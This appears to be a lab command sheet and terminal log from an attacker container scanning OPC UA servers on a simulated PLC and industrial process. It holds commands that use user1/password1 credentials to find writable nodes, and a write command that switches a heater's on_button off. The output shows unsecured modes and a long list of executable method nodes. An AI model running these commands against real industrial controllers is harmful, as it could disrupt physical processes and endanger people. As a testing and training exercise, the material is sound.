# executed inside the attacker from '/repositories/opcua/' folder

# PLC
# 'hello' scan
/opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1

# find editable nodes
/opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -ne

# find writable nodes
/opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -nw

# turn heater on/off
/opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on_button' --data False

# Industrial process
# Same commands as above but for the industrial process container
/opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1

# find editable nodes
/opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -ne

# find writable nodes 
/opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -nw

# turn heater on/off 
/opt/.venv/bin/python3 ./opcua_scan.py write_data -t '10.11.0.20-hello-scan-output.json' -a Username -u user1 -p password1 -r 'ns=1;s=on_button' --data False

# OUTPUT
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1



[+] opc.tcp://plc:4840/ - Valid OPC UA response, starting analysis
[*] opc.tcp://plc:4840/ - Available Endpoints:
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[!] opc.tcp://plc:4840/ - Security mode: None_
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[+] opc.tcp://plc:4840/ - Successful Username authentication


+----------------------+-----------------------------------+
|                      | Results                           |
+======================+===================================+
| Targets scanned      | 1 target(s)                       |
| Anonymous connection | ALLOWED (for 1 targets)           |
| Security mode        | Mode None ALLOWED (for 1 targets) |
| Authentication       | 1 successful authentication(s)    |
+----------------------+-----------------------------------+
                                                                                                                                        
┌──(root㉿42fe179373f2)-[/repositories/opcua-scan]
└─# /opt/.venv/bin/python3 ./opcua_scan.py server_config -t '10.11.0.9-hello-scan-output.json' -a Username -u user1 -p password1 -ne



[+] opc.tcp://plc:4840/ - Valid OPC UA response, starting analysis
[*] opc.tcp://plc:4840/ - Available Endpoints:
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[!] opc.tcp://plc:4840/ - Security mode: None_
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Basic256Sha256
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: Sign with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[*] opc.tcp://plc:4840/ - Endpoint: opc.tcp://plc:4840/
[*] opc.tcp://plc:4840/ - Security mode: SignAndEncrypt with Aes128_Sha256_RsaOaep
[!] opc.tcp://plc:4840/ - Authentication type accepted: Anonymous, Certificate, UserName
[*] opc.tcp://plc:4840/ - ----------------------------------------
[+] opc.tcp://plc:4840/ - Successful Username authentication
[*] opc.tcp://plc:4840/ - Interesting Nodes:
[*] opc.tcp://plc:4840/ - Name: 0:SetSubscriptionDurable - Id: i=12749
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ResendData - Id: i=12873
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RequestServerStateChange - Id: i=12886
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetMonitoredItems - Id: i=11492
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=17421
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddConnection - Id: i=17366
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveSecurityGroup - Id: i=15447
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddSecurityGroup - Id: i=15444
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetSecurityGroup - Id: i=15440
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetSecurityKeys - Id: i=15215
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveConnection - Id: i=17369
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16228
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15686
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15684
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16232
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16230
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16234
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16254
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15696
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16256
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16252
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16250
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15698
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddRole - Id: i=16301
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16217
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15674
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16221
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16219
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16223
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15672
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16265
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16263
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16267
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16261
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15710
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15708
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15720
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16276
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16274
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15722
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16278
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16272
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveRole - Id: i=16304
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16201
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16199
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15648
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16195
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15650
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16197
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16245
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16243
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=16043
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=16041
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16239
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16241
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveEndpoint - Id: i=16212
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddEndpoint - Id: i=16210
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveIdentity - Id: i=15662
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddIdentity - Id: i=15660
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveApplication - Id: i=16208
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddApplication - Id: i=16206
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateSigningRequest - Id: i=12737
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ApplyChanges - Id: i=12740
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=14105
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddCertificate - Id: i=14117
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CloseAndUpdate - Id: i=14114
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=14100
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=14098
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=14108
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveCertificate - Id: i=14119
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=14103
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=14111
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=14095
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=12647
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=12657
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CloseAndUpdate - Id: i=12666
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddCertificate - Id: i=12668
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=12650
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=12660
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveCertificate - Id: i=12670
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=12655
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=12652
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=12663
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=14142
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveCertificate - Id: i=14153
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddCertificate - Id: i=14151
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=14137
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=14134
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=14145
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=14129
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=14139
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CloseAndUpdate - Id: i=14148
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=14132
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:UpdateCertificate - Id: i=13737
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetRejectedList - Id: i=12777
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:FindAlias - Id: i=23476
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:FindAlias - Id: i=23494
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:FindAlias - Id: i=23485
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Respond - Id: i=9069
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Confirm - Id: i=9113
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Acknowledge - Id: i=9111
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:PlaceInService - Id: i=17870
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:TimedShelve - Id: i=9213
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OneShotShelve - Id: i=9212
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Unshelve - Id: i=9211
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=18199
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Suppress - Id: i=16403
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveFromService - Id: i=17869
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Unsuppress - Id: i=17868
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Silence - Id: i=16402
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ConditionRefresh - Id: i=3875
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Enable - Id: i=9027
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ConditionRefresh2 - Id: i=12912
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddComment - Id: i=9029
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Disable - Id: i=9028
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GenerateFileForRead - Id: i=15746
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GenerateFileForWrite - Id: i=15749
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Reset - Id: i=15794
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CloseAndCommit - Id: i=15751
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddVariables - Id: i=14555
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveVariables - Id: i=14558
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:ModifyFieldSelection - Id: i=15052
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddExtensionField - Id: i=15482
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveExtensionField - Id: i=15485
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:FindAlias - Id: i=23462
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:FindAlias - Id: i=23459
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateCredential - Id: i=17522
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Enable - Id: i=16440
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddComment - Id: i=16441
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Acknowledge - Id: i=16461
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Disable - Id: i=16439
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemovePublishedDataSet - Id: i=14499
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedEvents - Id: i=14496
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedDataItems - Id: i=14493
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveDataSetFolder - Id: i=16997
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddDataSetFolder - Id: i=16994
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedEventsTemplate - Id: i=16960
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedDataItemsTemplate - Id: i=16935
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddDataSetFolder - Id: i=16884
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemovePublishedDataSet - Id: i=14485
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedEventsTemplate - Id: i=16881
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedEvents - Id: i=14482
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:RemoveDataSetFolder - Id: i=16923
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedDataItems - Id: i=14479
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:AddPublishedDataItemsTemplate - Id: i=16842
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13931
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13928
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=13939
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13926
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13923
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13936
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13933
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13829
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13826
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13824
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13831
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13821
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=13837
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13834
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13897
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13892
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13894
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=13905
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13902
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13889
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13899
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13855
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13868
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13865
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:OpenWithMasks - Id: i=13871
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13863
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13860
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13858
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateFile - Id: i=13358
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:CreateDirectory - Id: i=13355
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:MoveOrCopy - Id: i=13363
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Delete - Id: i=17718
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Open - Id: i=13372
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Write - Id: i=13380
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:GetPosition - Id: i=13382
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Read - Id: i=13377
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Close - Id: i=13375
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:SetPosition - Id: i=13385
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:MoveOrCopy - Id: i=13395
[*] opc.tcp://plc:4840/ - UserExecutable: True
[*] opc.tcp://plc:4840/ - Name: 0:Delete - Id: i=13393
[*] opc.tcp://plc:4840/ - UserExecutable: True
